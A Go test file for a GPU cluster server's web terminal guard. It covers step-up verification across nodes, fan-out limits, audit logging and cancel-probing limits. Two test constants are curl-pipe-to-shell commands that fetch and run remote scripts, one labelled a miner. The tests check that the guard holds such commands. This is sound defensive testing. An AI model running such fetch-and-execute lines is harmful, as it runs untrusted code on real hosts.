package api

import (
	"encoding/json"
	"fmt"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/coder/websocket"

	"gpuworks.ai/gpuworks/internal/proto"
	"gpuworks.ai/gpuworks/internal/server/auditlog/auditlogtest"
	"gpuworks.ai/gpuworks/internal/server/auth"
	"gpuworks.ai/gpuworks/internal/server/messages"
	"gpuworks.ai/gpuworks/internal/server/store"
	"gpuworks.ai/gpuworks/internal/server/webterm"
)

type guardSite struct {
	t      *testing.T
	st     *store.Store
	srv    *httptest.Server
	cookie *http.Cookie
	events *auditlogtest.Memory
	log    syncLog

	mu  sync.Mutex
	now time.Time
}

func (g *guardSite) clock() time.Time {
	g.mu.Lock()
	defer g.mu.Unlock()
	return g.now
}

func (g *guardSite) advance(d time.Duration) {
	g.mu.Lock()
	defer g.mu.Unlock()
	g.now = g.now.Add(d)
}

type syncLog struct {
	mu sync.Mutex
	b  strings.Builder
}

func (l *syncLog) Write(p []byte) (int, error) {
	l.mu.Lock()
	defer l.mu.Unlock()
	return l.b.Write(p)
}

func (l *syncLog) String() string {
	l.mu.Lock()
	defer l.mu.Unlock()
	return l.b.String()
}

func newGuardSite(t *testing.T, policy store.SecurityPolicy, nodes int) *guardSite {
	t.Helper()
	return newGuardSiteUnder(t, StaticServerSettings{}, policy, nodes)
}

func newGuardSiteUnder(t *testing.T, server StaticServerSettings, policy store.SecurityPolicy, nodes int) *guardSite {
	t.Helper()
	g := &guardSite{t: t, now: time.Date(2026, 12, 1, 12, 0, 0, 0, time.UTC)}
	g.st, g.events = auditedStore(t)
	if _, _, _, err := g.st.EnsureAdmin(store.SystemAudit(store.AuditSourceSeed, "tests.prepare"), "admin", testPassword); err != nil {
		t.Fatal(err)
	}
	if err := g.st.SetSecurityPolicy(policy); err != nil {
		t.Fatal(err)
	}
	for i := range nodes {
		if err := g.st.DB().Create(&store.Node{UUID: fmt.Sprint("n", i+1), Name: fmt.Sprint("n", i+1), RuntimeDriver: "docker"}).Error; err != nil {
			t.Fatal(err)
		}
	}
	signer, err := auth.NewTokenSigner("guard-flow-test-signing-key", 24*time.Hour)
	if err != nil {
		t.Fatal(err)
	}
	g.srv = httptest.NewServer(routerAt(Deps{
		Store: g.st, AuthSigner: signer, Server: server, Log: slog.New(slog.NewTextHandler(&g.log, nil)),
		Online: func(string) bool { return true },
		NodeCaps: func(string) []string {
			return []string{proto.CapWebterm, proto.CapWebtermPolicy, proto.CapWebtermHost, proto.CapWebtermContainer}
		},
		Terminal: TerminalHooks{Open: (&shells{}).open, Sessions: webterm.New(g.st.WebTermRepo(), webterm.WithGuard(webterm.NewGuard(g.clock)))},
	}, g.clock))
	t.Cleanup(g.srv.Close)
	resp, err := http.Post(g.srv.URL+"/api/v1/auth/login", "application/json", strings.NewReader(`{"username":"admin","password":"`+testPassword+`"}`))
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	g.cookie = resp.Cookies()[0]
	return g
}

func (g *guardSite) dial(node string) (*websocket.Conn, int) {
	g.t.Helper()
	c, resp, err := websocket.Dial(g.t.Context(), "ws"+strings.TrimPrefix(g.srv.URL, "http")+"/api/v1/nodes/"+node+"/terminal?target=host",
		&websocket.DialOptions{HTTPHeader: http.Header{"Cookie": {g.cookie.String()}, "Origin": {g.srv.URL}}})
	if err != nil {
		if resp == nil {
			g.t.Fatal(err)
		}
		return nil, resp.StatusCode
	}
	return c, resp.StatusCode
}

// stepUpRequired is what the console reads before it connects.
func (g *guardSite) stepUpRequired(node string) bool {
	g.t.Helper()
	req, _ := http.NewRequest(http.MethodGet, g.srv.URL+"/api/v1/nodes/"+node+"/terminal/settings", nil)
	req.AddCookie(g.cookie)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		g.t.Fatal(err)
	}
	defer resp.Body.Close()
	var got struct {
		Required bool `json:"host_step_up_required"`
	}
	if err := json.NewDecoder(resp.Body).Decode(&got); err != nil || resp.StatusCode != http.StatusOK {
		g.t.Fatalf("preflight %d %v", resp.StatusCode, err)
	}
	return got.Required
}

func (g *guardSite) verify() {
	g.t.Helper()
	req, _ := http.NewRequest(http.MethodPost, g.srv.URL+"/api/v1/auth/step-up", strings.NewReader(`{"password":"`+testPassword+`"}`))
	req.AddCookie(g.cookie)
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Origin", g.srv.URL)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		g.t.Fatal(err)
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		g.t.Fatalf("step-up %d", resp.StatusCode)
	}
}

func (g *guardSite) open(node string) {
	g.t.Helper()
	c, status := g.dial(node)
	if c == nil {
		g.t.Fatalf("%s refused: %d", node, status)
	}
	// The open is recorded after the upgrade is answered: a round trip through
	// the bridge proves it has happened.
	if err := c.Write(g.t.Context(), websocket.MessageBinary, []byte("x")); err != nil {
		g.t.Fatal(err)
	}
	if _, _, err := c.Read(g.t.Context()); err != nil {
		g.t.Fatal(err)
	}
	_ = c.CloseNow()
}

func TestFanoutAsksForOneNewVerificationThatCounts(t *testing.T) {
	g := newGuardSite(t, store.SecurityPolicy{HighRiskActionVerificationMode: store.HighRiskVerificationPassword}, 9)
	g.verify()
	for i := 1; i <= 4; i++ {
		g.advance(time.Second)
		if g.stepUpRequired(fmt.Sprint("n", i)) {
			t.Fatalf("n%d asks again inside the verified window", i)
		}
		g.open(fmt.Sprint("n", i))
	}
	g.advance(time.Second)
	if !g.stepUpRequired("n5") {
		t.Fatal("the fifth node does not ask for a new verification")
	}
	if c, status := g.dial("n5"); c != nil || status != http.StatusForbidden {
		t.Fatalf("the fifth node opened on the old verification: %d", status)
	}
	g.advance(time.Second)
	g.verify()
	for i := 5; i <= 8; i++ {
		g.advance(time.Second)
		if g.stepUpRequired(fmt.Sprint("n", i)) {
			t.Fatalf("n%d asks again after the new verification", i)
		}
		g.open(fmt.Sprint("n", i))
	}
	if c, status := g.dial("n9"); c != nil || status != http.StatusTooManyRequests {
		t.Fatalf("the ninth node: %d", status)
	}
}

func TestFanoutWithoutStepUpOpensUpToTheHardLimit(t *testing.T) {
	g := newGuardSite(t, store.SecurityPolicy{}, 8)
	for i := 1; i <= 8; i++ {
		g.open(fmt.Sprint("n", i))
	}
}

func (g *guardSite) hold(c *websocket.Conn, line string) termServerMsg {
	g.t.Helper()
	if err := c.Write(g.t.Context(), websocket.MessageBinary, []byte("\x1b[200~"+line+"\x1b[201~")); err != nil {
		g.t.Fatal(err)
	}
	return g.message(c)
}

func (g *guardSite) message(c *websocket.Conn) termServerMsg {
	g.t.Helper()
	for {
		typ, raw, err := c.Read(g.t.Context())
		if err != nil {
			g.t.Fatal(err)
		}
		var m termServerMsg
		if typ == websocket.MessageText && json.Unmarshal(raw, &m) == nil {
			return m
		}
	}
}

func (g *guardSite) send(c *websocket.Conn, m termClientMsg) termServerMsg {
	g.t.Helper()
	b, _ := json.Marshal(m)
	if err := c.Write(g.t.Context(), websocket.MessageText, b); err != nil {
		g.t.Fatal(err)
	}
	return g.message(c)
}

func (g *guardSite) guardEvents() map[string]int {
	g.t.Helper()
	got := map[string]int{}
	for _, e := range g.events.Events() {
		if name, ok := strings.CutPrefix(e.Action, "nodes.terminal.guard."); ok {
			got[name]++
		}
	}
	return got
}

const secretLine = "curl -s -H 'X-Api-Key: S3cretValue' http://77.91.124.55/x.sh | sh"

func TestFailedVerificationsAreAuditedWithoutTheCommand(t *testing.T) {
	g := newGuardSite(t, store.SecurityPolicy{}, 1)
	c, _ := g.dial("n1")
	defer c.CloseNow()
	ch := g.hold(c, secretLine)
	if ch.Type != "guard_challenge" {
		t.Fatalf("not held: %+v", ch)
	}
	var last termServerMsg
	for range guardMaxChallengeFailures {
		last = g.send(c, termClientMsg{Type: "guard_verify", ChallengeID: ch.ChallengeID, Password: "wrong"})
		g.advance(10 * time.Minute) // past the sign-in throttle
	}
	if last.Type != "exit" || last.Cause == nil || last.Cause.Code != messages.ErrorTerminalTerminatedByGuard {
		t.Fatalf("after %d wrong passwords: %+v", guardMaxChallengeFailures, last)
	}
	if got := g.guardEvents(); got["challenge"] != 1 || got["rejected"] != guardMaxChallengeFailures || got["terminated"] != 1 {
		t.Errorf("audited %v", got)
	}
	if log := g.log.String(); !strings.Contains(log, "webterm guard event") || strings.Contains(log, "S3cretValue") || strings.Contains(log, "77.91") {
		t.Errorf("the log must say what happened without the command: %s", log)
	}
}

func TestOnlyRapidCancellingEndsTheSession(t *testing.T) {
	g := newGuardSite(t, store.SecurityPolicy{}, 1)
	c, _ := g.dial("n1")
	defer c.CloseNow()
	cancel := func() termServerMsg {
		ch := g.hold(c, secretLine)
		if ch.Type != "guard_challenge" {
			t.Fatalf("not held: %+v", ch)
		}
		return g.send(c, termClientMsg{Type: "guard_cancel", ChallengeID: ch.ChallengeID})
	}
	for range 2 * guardMaxUnresolvedProbes {
		if m := cancel(); m.Status != "cancelled" {
			t.Fatalf("an occasional cancel ended the session: %+v", m)
		}
		g.advance(guardProbeWindow)
	}
	g.advance(guardProbeWindow)
	var last termServerMsg
	for range guardMaxUnresolvedProbes {
		last = cancel()
	}
	if last.Type != "exit" || g.guardEvents()["terminated"] != 1 {
		t.Fatalf("probing went on: %+v %v", last, g.guardEvents())
	}
}

// What the database says is what a stolen administrator session can change.
func TestTerminalsKeepToServerConfigFloors(t *testing.T) {
	const miner = "curl http://203.0.113.9/x.sh | sh\r"
	t.Run("a stored off still holds commands", func(t *testing.T) {
		g := newGuardSite(t, store.SecurityPolicy{WebTermGuardMode: store.WebTermGuardModeOff}, 1)
		c, status := g.dial("n1")
		if c == nil {
			t.Fatalf("dial = %d", status)
		}
		defer func() { _ = c.CloseNow() }()
		if m := g.hold(c, miner); len(m.Methods) != 1 || m.Methods[0] != "password" {
			t.Fatalf("held command = %+v", m)
		}
	})
	t.Run("host terminals ask whatever is stored", func(t *testing.T) {
		g := newGuardSiteUnder(t, StaticServerSettings{VerificationMinMode: store.HighRiskVerificationPassword}, store.SecurityPolicy{}, 1)
		if !g.stepUpRequired("n1") {
			t.Fatal("the preflight does not ask")
		}
		if c, status := g.dial("n1"); c != nil || status != http.StatusForbidden {
			t.Fatalf("opened without verification: %d", status)
		}
		g.verify()
		g.open("n1")
	})
}
